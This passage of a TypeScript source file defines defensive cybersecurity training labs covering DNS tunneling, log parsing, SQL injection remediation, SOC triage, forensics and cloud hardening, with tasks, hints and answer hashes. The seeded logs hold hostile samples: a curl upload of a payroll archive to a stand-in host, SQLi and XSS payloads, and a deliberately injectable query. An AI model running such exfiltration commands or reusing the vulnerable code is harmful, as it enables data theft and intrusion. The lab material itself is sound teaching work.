    ],
  },

  // =========================================================================
  // NETWORKING & PACKET TOPOLOGY LAB
  // =========================================================================
  {
    id: 'net-packet-topology',
    code: 'NET-01',
    title: 'Network Topology & DNS Beaconing Lab',
    subtitle: 'Trace suspicious lateral flows and uncover C2 DNS exfiltration inside a controlled capture.',
    category: 'networking',
    categoryLabel: 'Networking',
    difficulty: 'Intermediate',
    durationMinutes: 35,
    environmentLabel: 'Controlled Network Dataset + Linux Shell',
    description:
      'Examine the interactive DRAQENOR segmented enterprise topology alongside exported flow and DNS query captures (`captures/flows.csv`, `captures/dns.log`). Spot anomalous egress beaconing and document the compromised internal host.',
    learningObjectives: [
      'Interpret segmented firewall, DMZ, internal database, and SIEM topology.',
      'Detect high-frequency DNS subdomain tunneling patterns.',
      'Identify lateral movement from compromised DMZ hosts.',
    ],
    conceptNotes: [
      {
        heading: 'DNS Tunneling Indicators',
        body: 'Attackers encode exfiltrated bytes inside long, high-entropy DNS subdomains directed at a single authoritative domain.',
        command: 'awk \'{print $3}\' captures/dns.log | sort | uniq -c | sort -nr | head',
      },
    ],
    topology: {
      nodes: [
        { id: 'ext', label: 'External Host', ip: '198.51.100.204', role: 'attacker', x: 75, y: 120, note: 'Suspicious C2 & DNS endpoint' },
        { id: 'fw', label: 'Perimeter FW', ip: '203.0.113.1', role: 'firewall', x: 225, y: 120, note: 'DMZ inspection boundary' },
        { id: 'web', label: 'DMZ Web-01', ip: '10.10.1.15', role: 'web', x: 375, y: 65, note: 'Public HTTPS ingress' },
        { id: 'dns', label: 'DNS Resolver', ip: '10.10.2.53', role: 'dns', x: 375, y: 185, note: 'Logs outbound queries' },
        { id: 'ws', label: 'Workstation-07', ip: '10.20.9.44', role: 'workstation', x: 525, y: 185, note: 'Check for beaconing' },
        { id: 'db', label: 'Vault DB', ip: '10.30.0.12', role: 'db', x: 525, y: 65, note: 'Restricted subnet' },
      ],
      edges: [
        { from: 'ext', to: 'fw', protocol: 'HTTPS / DNS', suspicious: true },
        { from: 'fw', to: 'web', protocol: 'TCP/443' },
        { from: 'fw', to: 'dns', protocol: 'UDP/53', suspicious: true },
        { from: 'web', to: 'db', protocol: 'TCP/5432' },
        { from: 'ws', to: 'dns', protocol: 'UDP/53', suspicious: true },
        { from: 'ws', to: 'db', protocol: 'TCP/5432 (BLOCKED)' },
      ],
    },
    seededFiles: [
      {
        relPath: 'README.txt',
        content: 'DRAQENOR NET-01 // Inspect captures/flows.csv and captures/dns.log.\n',
      },
      {
        relPath: 'captures/flows.csv',
        content: [
          'timestamp,src_ip,dst_ip,dst_port,proto,bytes_out',
          '09:00:01,10.10.1.15,10.30.0.12,5432,TCP,4200',
          '09:00:05,10.20.9.44,198.51.100.204,443,TCP,1842000',
          '09:01:05,10.20.9.44,198.51.100.204,443,TCP,962100',
          '09:02:05,10.20.9.44,198.51.100.204,443,TCP,1411000',
          '09:03:00,10.10.1.15,203.0.113.10,443,TCP,3100',
          '',
        ].join('\n'),
      },
      {
        relPath: 'captures/dns.log',
        content: [
          '09:00:10 10.10.1.15  api.internal.local',
          '09:00:12 10.20.9.44  a9f3c2d10b4e.exfil.cobalt-demo.invalid',
          '09:00:22 10.20.9.44  7e11ab9c4f22.exfil.cobalt-demo.invalid',
          '09:00:32 10.20.9.44  c840de77b109.exfil.cobalt-demo.invalid',
          '09:00:42 10.20.9.44  11ab34cd56ef.exfil.cobalt-demo.invalid',
          '09:01:00 10.10.1.15  updates.ubuntu.com',
          '',
        ].join('\n'),
      },
    ],
    tasks: [
      {
        id: 'net1-host',
        title: 'Identify compromised internal host IP',
        instruction: 'Submit the internal IP exhibiting periodic HTTPS exfiltration and DNS tunneling.',
        hint: 'Correlate large `bytes_out` in `captures/flows.csv` with encoded subdomains in `captures/dns.log`.',
        demoCommand: 'cat captures/flows.csv && echo "---" && cat captures/dns.log',
        points: 100,
        checkKind: 'answer_check',
        requiresAnswer: true,
        answerPlaceholder: '10.20.x.x',
        rules: [
          {
            type: 'answer_sha256',
            acceptedHashes: [sha256('10.20.9.44')],
            failHint: 'Check which internal host repeatedly sends MBs to 198.51.100.204.',
          },
        ],
      },
      {
        id: 'net1-domain',
        title: 'Submit suspicious tunneling base domain',
        instruction: 'Submit the base domain receiving hex-encoded DNS queries (e.g. `exfil.example.invalid`).',
        hint: 'Inspect `captures/dns.log` for repeated hex-prefixed subdomains.',
        points: 125,
        checkKind: 'answer_check',
        requiresAnswer: true,
        answerPlaceholder: 'exfil....invalid',
        rules: [
          {
            type: 'answer_sha256',
            acceptedHashes: [sha256('exfil.cobalt-demo.invalid'), sha256('cobalt-demo.invalid')],
            failHint: 'Look at the recurring suffix in captures/dns.log.',
          },
        ],
      },
      {
        id: 'net1-iocs',
        title: 'Save blocklist IOC file',
        instruction: 'Write both `198.51.100.204` and `exfil.cobalt-demo.invalid` into `~/net/blocklist.txt`.',
        hint: 'Use `mkdir -p ~/net && printf "198.51.100.204\\nexfil.cobalt-demo.invalid\\n" > ~/net/blocklist.txt`.',
        demoCommand: 'mkdir -p ~/net && printf "198.51.100.204\\nexfil.cobalt-demo.invalid\\n" > ~/net/blocklist.txt',
        points: 75,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'net/blocklist.txt',
            mustContain: ['198.51.100.204', 'cobalt-demo.invalid'],
            failHint: 'net/blocklist.txt must include 198.51.100.204 and cobalt-demo.invalid.',
          },
        ],
      },
    ],
  },

  // =========================================================================
  // PYTHON SECURITY AUTOMATION LAB
  // =========================================================================
  {
    id: 'python-soc-parser',
    code: 'PY-01',
    title: 'Python IOC Extractor & Log Analyzer',
    subtitle: 'Write and execute a real Python 3 script to parse security logs into structured alerts.',
    category: 'python',
    categoryLabel: 'Python Security',
    difficulty: 'Intermediate',
    durationMinutes: 40,
    environmentLabel: 'Isolated Python 3.11 + Linux Shell',
    description:
      'Build practical automation with Python 3 standard library modules (`re`, `collections`, `json`). Parse `data/proxy.log`, extract malicious user agents and high-risk IPv4 actors, and have the backend execute your script directly against the log.',
    learningObjectives: [
      'Parse raw HTTP/proxy logs using compiled regular expressions.',
      'Aggregate counts using `collections.Counter`.',
      'Emit machine-readable JSON alerts suitable for SIEM ingestion.',
    ],
    conceptNotes: [
      {
        heading: 'IPv4 Extraction Regex',
        body: 'Combine `re.findall()` with `Counter` to count source frequencies without brittle string splitting.',
        command: 'python3 -c "import re; print(re.findall(r\'\\d+\\.\\d+\\.\\d+\\.\\d+\', open(\'data/proxy.log\').read()))"',
      },
    ],
    seededFiles: [
      {
        relPath: 'README.txt',
        content: 'DRAQENOR PY-01 // Implement analyze.py reading data/proxy.log.\n',
      },
      {
        relPath: 'data/proxy.log',
        content: [
          '198.51.100.88 - "GET /admin HTTP/1.1" 403 "sqlmap/1.7"',
          '198.51.100.88 - "GET /api/users?id=1%20OR%201=1 HTTP/1.1" 400 "sqlmap/1.7"',
          '10.10.4.12 - "GET /dashboard HTTP/1.1" 200 "Mozilla/5.0"',
          '203.0.113.55 - "GET /.env HTTP/1.1" 404 "curl/8.0"',
          '198.51.100.88 - "GET /login HTTP/1.1" 401 "sqlmap/1.7"',
          '',
        ].join('\n'),
      },
    ],
    tasks: [
      {
        id: 'py1-script',
        title: 'Write executable Python parser ~/analyze.py',
        instruction:
          'Create `~/analyze.py` that reads `data/proxy.log` and prints JSON (or text) reporting the top attacking IP (`198.51.100.88`), its hit count (`3`), and scanner signature (`sqlmap`).',
        hint: 'Use Python `re`, `collections.Counter`, and `json.dumps()`.',
        demoCommand:
          'cat <<\'EOF\' > ~/analyze.py\nimport json, re\nfrom collections import Counter\ntext = open("data/proxy.log").read()\nips = Counter(re.findall(r"\\b(?:\\d{1,3}\\.){3}\\d{1,3}\\b", text))\ntop_ip, count = ips.most_common(1)[0]\nscanners = sorted(set(re.findall(r"sqlmap/[0-9.]+", text)))\nprint(json.dumps({"top_ip": top_ip, "count": count, "scanners": scanners}, indent=2))\nEOF\npython3 ~/analyze.py',
        points: 200,
        checkKind: 'script_output',
        rules: [
          {
            type: 'exec_output',
            commandRelPath: 'analyze.py',
            runner: 'python3',
            expectedContains: ['198.51.100.88', '3', 'sqlmap'],
            failHint: 'Running `python3 ~/analyze.py` must print 198.51.100.88, 3, and sqlmap.',
          },
        ],
      },
      {
        id: 'py1-output-file',
        title: 'Persist JSON alert summary',
        instruction: 'Save your analyzer output to `~/alerts/proxy_summary.json`.',
        hint: 'Run `mkdir -p ~/alerts && python3 ~/analyze.py > ~/alerts/proxy_summary.json`.',
        demoCommand: 'mkdir -p ~/alerts && python3 ~/analyze.py > ~/alerts/proxy_summary.json',
        points: 100,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'alerts/proxy_summary.json',
            mustContain: ['198.51.100.88', 'sqlmap'],
            failHint: 'alerts/proxy_summary.json must contain the extracted top IP and scanner signature.',
          },
        ],
      },
    ],
  },

  // =========================================================================
  // WEB SECURITY / OWASP CODE & LOG AUDIT LAB
  // =========================================================================
  {
    id: 'web-owasp-audit',
    code: 'WEB-01',
    title: 'Web Security & OWASP Remediation Audit',
    subtitle: 'Spot SQL injection in source code, trace attack logs, and write a parameterized fix.',
    category: 'web',
    categoryLabel: 'Web Security',
    difficulty: 'Intermediate',
    durationMinutes: 35,
    environmentLabel: 'Isolated Source Audit Sandbox',
    description:
      'Review an intentionally vulnerable Python database helper (`app/user_repo.py`) alongside HTTP access logs (`app/access.log`). Identify the injection vector and author a parameterized replacement inside `app/user_repo_fixed.py`.',
    learningObjectives: [
      'Recognize string-interpolated SQL queries vulnerable to SQL injection.',
      'Implement parameterized queries using placeholder binding (`?`).',
      'Correlate web access logs to exploit payloads.',
    ],
    conceptNotes: [
      {
        heading: 'Parameterized Queries Stop SQLi',
        body: 'Never concatenate untrusted input into SQL strings. Pass values separately as a tuple to `cursor.execute("... WHERE email = ?", (email,))`.',
        command: 'cat app/user_repo.py',
      },
    ],
    seededFiles: [
      {
        relPath: 'README.txt',
        content: 'DRAQENOR WEB-01 // Inspect app/user_repo.py and write a safe fix in app/user_repo_fixed.py.\n',
      },
      {
        relPath: 'app/user_repo.py',
        content: [
          'import sqlite3',
          '',
          'def find_user_by_email(conn: sqlite3.Connection, email: str):',
          '    cur = conn.cursor()',
          '    # VULNERABLE: string interpolation allows SQL injection',
          '    query = f"SELECT id, email, role FROM users WHERE email = \'{email}\'"',
          '    return cur.execute(query).fetchone()',
          '',
        ].join('\n'),
      },
      {
        relPath: 'app/access.log',
        content: [
          '203.0.113.71 "GET /api/user?email=alice@corp.local HTTP/1.1" 200',
          '203.0.113.71 "GET /api/user?email=x%27%20OR%20%271%27=%271 HTTP/1.1" 200',
          '203.0.113.71 "GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1" 400',
          '',
        ].join('\n'),
      },
    ],
    tasks: [
      {
        id: 'web1-fix',
        title: 'Write parameterized fix app/user_repo_fixed.py',
        instruction:
          'Create `app/user_repo_fixed.py` using a parameterized SQLite query (`WHERE email = ?` and passing `(email,)`), with NO f-string SQL interpolation.',
        hint: 'Use `cur.execute("SELECT id, email, role FROM users WHERE email = ?", (email,))`.',
        demoCommand:
          'cat <<\'EOF\' > app/user_repo_fixed.py\nimport sqlite3\n\ndef find_user_by_email(conn: sqlite3.Connection, email: str):\n    cur = conn.cursor()\n    return cur.execute(\n        "SELECT id, email, role FROM users WHERE email = ?",\n        (email,),\n    ).fetchone()\nEOF',
        points: 175,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'app/user_repo_fixed.py',
            mustContain: ['def find_user_by_email', 'WHERE email = ?', '(email,)'],
            mustNotMatchRegex: ['f"SELECT', "f'SELECT", '\\+\\s*email'],
            failHint: 'Use parameterized `WHERE email = ?` with `(email,)` and remove f-string/concatenation SQL.',
          },
        ],
      },
      {
        id: 'web1-ip',
        title: 'Identify attacker IP in access.log',
        instruction: 'Submit the source IP launching SQLi and XSS probes in `app/access.log`.',
        hint: 'Inspect `app/access.log`.',
        points: 75,
        checkKind: 'answer_check',
        requiresAnswer: true,
        answerPlaceholder: 'IP address',
        rules: [
          {
            type: 'answer_sha256',
            acceptedHashes: [sha256('203.0.113.71')],
            failHint: 'Check the IP recorded in app/access.log.',
          },
        ],
      },
    ],
  },

  // =========================================================================
  // SOC BLUE TEAM INCIDENT TRIAGE
  // =========================================================================
  {
    id: 'soc-siem-triage',
    code: 'SOC-01',
    title: 'SOC Blue Team: Intrusion Timeline Triage',
    subtitle: 'Correlate auth, proxy, and endpoint alerts to reconstruct a multi-stage attack.',
    category: 'soc',
    categoryLabel: 'SOC Operations',
    difficulty: 'Advanced',
    durationMinutes: 40,
    environmentLabel: 'Isolated Multi-Log Investigation Workspace',
    description:
      'Work a live Tier-2 SOC incident ticket. Correlate SSH authentication records, endpoint process alerts, and egress proxy transfers inside `siem/` to pinpoint initial access, the compromised account, and the exfiltrated archive.',
    learningObjectives: [
      'Correlate timestamps across multiple heterogeneous log sources.',
      'Reconstruct initial access → staging → exfiltration kill chain.',
      'Draft an actionable incident response report with evidence.',
    ],
    conceptNotes: [
      {
        heading: 'Cross-Source Timeline Building',
        body: 'Sort events chronologically across all logs to turn disconnected clues into one coherent attacker story.',
        command: 'grep -iE "accepted|tar|exfil|curl" siem/*.log',
      },
    ],
    seededFiles: [
      {
        relPath: 'README.txt',
        content: 'DRAQENOR SOC-01 // Reconstruct the intrusion from siem/auth.log and siem/edr.log.\n',
      },
      {
        relPath: 'siem/auth.log',
        content: [
          '14:10:02 sshd: Failed password for svc_deploy from 192.0.2.77',
          '14:10:04 sshd: Failed password for svc_deploy from 192.0.2.77',
          '14:10:19 sshd: Accepted password for svc_deploy from 192.0.2.77',
          '14:15:00 sshd: Accepted publickey for ops_lead from 10.0.1.9',
          '',
        ].join('\n'),
      },
      {
        relPath: 'siem/edr.log',
        content: [
          '14:11:05 proc=whoami user=svc_deploy parent=bash',
          '14:12:44 proc=tar cmd="tar -czf /tmp/q4_payroll.tar.gz /srv/finance" user=svc_deploy',
          '14:13:09 proc=curl cmd="curl -T /tmp/q4_payroll.tar.gz https://drop.evil-demo.invalid/u" user=svc_deploy',
          '',
        ].join('\n'),
      },
    ],
    tasks: [
      {
        id: 'soc1-account',
        title: 'Identify compromised account',
        instruction: 'Submit the username compromised via SSH password brute-force in `siem/auth.log`.',
        hint: 'Check the `Accepted password` entry in `siem/auth.log`.',
        demoCommand: 'grep "Accepted" siem/auth.log',
        points: 100,
        checkKind: 'answer_check',
        requiresAnswer: true,
        answerPlaceholder: 'username',
        rules: [
          {
            type: 'answer_sha256',
            acceptedHashes: [sha256('svc_deploy')],
            failHint: 'Look at which user had repeated failures followed by Accepted password.',
          },
        ],
      },
      {
        id: 'soc1-archive',
        title: 'Identify staged archive filename',
        instruction: 'Submit the name of the archive staged and uploaded by the attacker (e.g. `archive.tar.gz`).',
        hint: 'Inspect `siem/edr.log`.',
        points: 100,
        checkKind: 'answer_check',
        requiresAnswer: true,
        answerPlaceholder: 'filename.tar.gz',
        rules: [
          {
            type: 'answer_sha256',
            acceptedHashes: [sha256('q4_payroll.tar.gz'), sha256('/tmp/q4_payroll.tar.gz')],
            failHint: 'Check the tar command in siem/edr.log.',
          },
        ],
      },
      {
        id: 'soc1-report',
        title: 'Produce SOC incident timeline report',
        instruction:
          'Save `~/reports/incident_soc01.md` containing the attacker IP (`192.0.2.77`), compromised user (`svc_deploy`), exfiltrated file (`q4_payroll.tar.gz`), and containment recommendation (`revoke` or `disable` or `rotate`).',
        hint: 'Document findings clearly inside `~/reports/incident_soc01.md`.',
        demoCommand:
          'mkdir -p ~/reports && cat <<EOF > ~/reports/incident_soc01.md\n# SOC-01 Incident Report\n- Attacker IP: 192.0.2.77\n- Compromised User: svc_deploy\n- Staged Exfil: q4_payroll.tar.gz\n- Containment: disable svc_deploy, block 192.0.2.77, rotate credentials.\nEOF',
        points: 150,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'reports/incident_soc01.md',
            mustContain: ['192.0.2.77', 'svc_deploy', 'q4_payroll.tar.gz'],
            mustMatchRegex: ['(?i)(revoke|disable|rotate|block)'],
            failHint: 'Include attacker IP, compromised user, archive filename, and containment action.',
          },
        ],
      },
    ],
  },

  // =========================================================================
  // DIGITAL FORENSICS LAB
  // =========================================================================
  {
    id: 'forensics-evidence',
    code: 'FOR-01',
    title: 'Digital Forensics & Artifact Recovery',
    subtitle: 'Locate hidden staged payloads, verify chain-of-custody hashes, and preserve evidence.',
    category: 'forensics',
    categoryLabel: 'Digital Forensics',
    difficulty: 'Intermediate',
    durationMinutes: 30,
    environmentLabel: 'Isolated Evidence Vault Shell',
    description:
      'Practice methodical evidence collection inside a simulated compromised directory tree (`evidence/`). Locate an obfuscated staging note using `find`, compute SHA-256 chain-of-custody hashes, and write a forensic custody manifest.',
    learningObjectives: [
      'Traverse deep directory trees using `find` with type and name filters.',
      'Generate immutable SHA-256 chain-of-custody records.',
      'Preserve recovered evidence tokens accurately.',
    ],
    conceptNotes: [
      {
        heading: 'Recursive Artifact Discovery',
        body: 'Attackers tuck staging notes inside boring nested folders. Use `find` to list every hidden and normal file in seconds.',
        command: 'find evidence/ -type f',
      },
    ],
    seededFiles: [
      {
        relPath: 'README.txt',
        content: 'DRAQENOR FOR-01 // Traverse evidence/ and locate the attacker staging artifact.\n',
      },
      {
        relPath: 'evidence/var/cache/pkg/empty.txt',
        content: 'normal cache metadata\n',
      },
      {
        relPath: 'evidence/var/tmp/.stage/readme_cache/.payload_note',
        content: 'STAGED_MARKER=DRQ{forensics_chain_preserved_07}\nOPERATOR=phantom_drill\n',
      },
      {
        relPath: 'evidence/etc/app/version.txt',
        content: 'release=4.9.2\n',
      },
    ],
    tasks: [
      {
        id: 'for1-marker',
        title: 'Recover hidden STAGED_MARKER token',
        instruction: 'Use `find` to locate the hidden staging note inside `evidence/` and submit the `DRQ{...}` marker.',
        hint: 'Run `find evidence/ -type f -name ".*"` and read the discovered file.',
        demoCommand: 'find evidence/ -type f -name ".*" -exec cat {} +',
        points: 150,
        checkKind: 'answer_check',
        requiresAnswer: true,
        answerPlaceholder: 'DRQ{...}',
        rules: [
          {
            type: 'answer_sha256',
            acceptedHashes: [sha256('DRQ{forensics_chain_preserved_07}', true)],
            caseSensitive: true,
            failHint: 'Check all dotfiles inside evidence/ using `find`.',
          },
        ],
      },
      {
        id: 'for1-custody',
        title: 'Generate SHA-256 chain-of-custody manifest',
        instruction: 'Write the SHA-256 digest of `evidence/var/tmp/.stage/readme_cache/.payload_note` into `~/custody/manifest.sha256`.',
        hint: 'Run `mkdir -p ~/custody && sha256sum evidence/var/tmp/.stage/readme_cache/.payload_note > ~/custody/manifest.sha256`.',
        demoCommand: 'mkdir -p ~/custody && sha256sum evidence/var/tmp/.stage/readme_cache/.payload_note > ~/custody/manifest.sha256',
        points: 100,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'custody/manifest.sha256',
            mustContain: ['.payload_note'],
            mustMatchRegex: ['[a-f0-9]{64}'],
            failHint: 'custody/manifest.sha256 must contain the full 64-character SHA-256 hash and filename.',
          },
        ],
      },
    ],
  },

  // =========================================================================
  // CLOUD & DEVSECOPS HARDENING LAB
  // =========================================================================
  {
    id: 'cloud-devsecops-hardening',
    code: 'CLD-01',
    title: 'Cloud IAM & Container Hardening',
    subtitle: 'Eliminate wildcard IAM policies, root containers, and hardcoded secrets.',
    category: 'cloud',
    categoryLabel: 'Cloud & DevSecOps',
    difficulty: 'Advanced',
    durationMinutes: 35,
    environmentLabel: 'Isolated DevSecOps Audit Workspace',
    description:
      'Audit a flawed deployment repository containing `cloud/Dockerfile` and `cloud/iam-policy.json`. Remediate container privilege escalation risks, pin image versions, and restrict wildcard cloud permissions.',
    learningObjectives: [
      'Spot container anti-patterns (`USER root`, `:latest`, embedded `ENV` secrets).',
      'Enforce non-root container execution and explicit version pinning.',
      'Replace wildcard IAM actions (`"*"`) with least-privilege scoped permissions.',
    ],
    conceptNotes: [
      {
        heading: 'Container Least Privilege',
        body: 'Always pin base images to explicit versions or digests, run as a dedicated non-root `USER`, and never bake API secrets inside `ENV` instructions.',
        command: 'cat cloud/Dockerfile && echo "---" && cat cloud/iam-policy.json',
      },
    ],
    seededFiles: [
      {
        relPath: 'README.txt',
        content: 'DRAQENOR CLD-01 // Produce cloud/Dockerfile.fixed and cloud/iam-policy.fixed.json.\n',
      },
      {
        relPath: 'cloud/Dockerfile',
        content: [
          'FROM node:latest',
          'ENV DB_PASSWORD=hardcoded_training_secret_123',
          'WORKDIR /app',
          'COPY . .',
          'USER root',
          'CMD ["node", "server.js"]',
          '',
        ].join('\n'),
      },
      {
        relPath: 'cloud/iam-policy.json',
        content: JSON.stringify(
          {
            Version: '2012-10-17',
            Statement: [
              {
                Effect: 'Allow',
                Action: '*',
                Resource: '*',
              },
            ],
          },
          null,
          2
        ) + '\n',
      },
    ],
    tasks: [
      {
        id: 'cld1-docker',
        title: 'Harden container image (cloud/Dockerfile.fixed)',
        instruction:
          'Write `cloud/Dockerfile.fixed` pinning a versioned Node tag (no `:latest`), removing `DB_PASSWORD`, and switching to a non-root `USER` (not `root`).',
        hint: 'Use e.g. `FROM node:22-alpine`, add `RUN adduser -D appuser`, and `USER appuser`.',
        demoCommand:
          'cat <<\'EOF\' > cloud/Dockerfile.fixed\nFROM node:22-alpine\nWORKDIR /app\nCOPY --chown=node:node . .\nUSER node\nCMD ["node", "server.js"]\nEOF',
        points: 150,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'cloud/Dockerfile.fixed',
            mustMatchRegex: ['(?m)^FROM\\s+node:[0-9]', '(?m)^USER\\s+(?!root\\b)\\S+'],
            mustNotMatchRegex: [':latest', 'DB_PASSWORD', '(?m)^USER\\s+root\\s*$'],
            failHint: 'Pin a numeric node tag, omit DB_PASSWORD, and set a non-root USER.',
          },
        ],
      },
      {
        id: 'cld1-iam',
        title: 'Scope IAM policy to least privilege',
        instruction:
          'Write `cloud/iam-policy.fixed.json` removing wildcard `"*"` Action/Resource and granting only `s3:GetObject` on a specific bucket ARN.',
        hint: 'Keep valid JSON structure with `Action: ["s3:GetObject"]` and a scoped ARN like `arn:aws:s3:::draqenor-logs/*` (no bare `"*"`).',
        demoCommand:
          'cat <<\'EOF\' > cloud/iam-policy.fixed.json\n{\n  "Version": "2012-10-17",\n  "Statement": [\n    {\n      "Effect": "Allow",\n      "Action": ["s3:GetObject"],\n      "Resource": "arn:aws:s3:::draqenor-logs/readonly/*"\n    }\n  ]\n}\nEOF',
        points: 150,
        checkKind: 'workspace_file',
        rules: [
          {
            type: 'file_exists',
            relPath: 'cloud/iam-policy.fixed.json',
            mustContain: ['s3:GetObject', 'arn:aws:s3:::'],
            mustNotMatchRegex: ['"Action"\\s*:\\s*"\\*"', '"Resource"\\s*:\\s*"\\*"'],
            failHint: 'Replace bare "*" Action/Resource with scoped s3:GetObject and a specific arn:aws:s3::: resource.',
          },
        ],
      },
    ],
  },
];

export function getPublicCyberLabs(): PublicCyberLab[] {
  return SERVER_CYBER_LABS.map((lab) => {
    const pointsTotal = lab.tasks.reduce((sum, task) => sum + task.points, 0);
    return {
      id: lab.id,
      code: lab.code,
      title: lab.title,
      subtitle: lab.subtitle,
      category: lab.category,
      categoryLabel: lab.categoryLabel,
      difficulty: lab.difficulty,
      linuxLevel: lab.linuxLevel,
      durationMinutes: lab.durationMinutes,
      environmentLabel: lab.environmentLabel,
      pointsTotal,
      description: lab.description,
      learningObjectives: lab.learningObjectives,
      conceptNotes: lab.conceptNotes,
      seededFilesPreview: lab.seededFiles.map((f) => f.relPath),
      topology: lab.topology,
      tasks: lab.tasks.map((task) => ({
        id: task.id,
        title: task.title,
        instruction: task.instruction,
        hint: task.hint,
        demoCommand: task.demoCommand,
        points: task.points,
        checkKind: task.checkKind,
        requiresAnswer: task.requiresAnswer,
        answerPlaceholder: task.answerPlaceholder,
      })),
    };
  });
}

export function getServerCyberLab(labId: string): ServerCyberLab | undefined {
  return SERVER_CYBER_LABS.find((lab) => lab.id === labId);
}
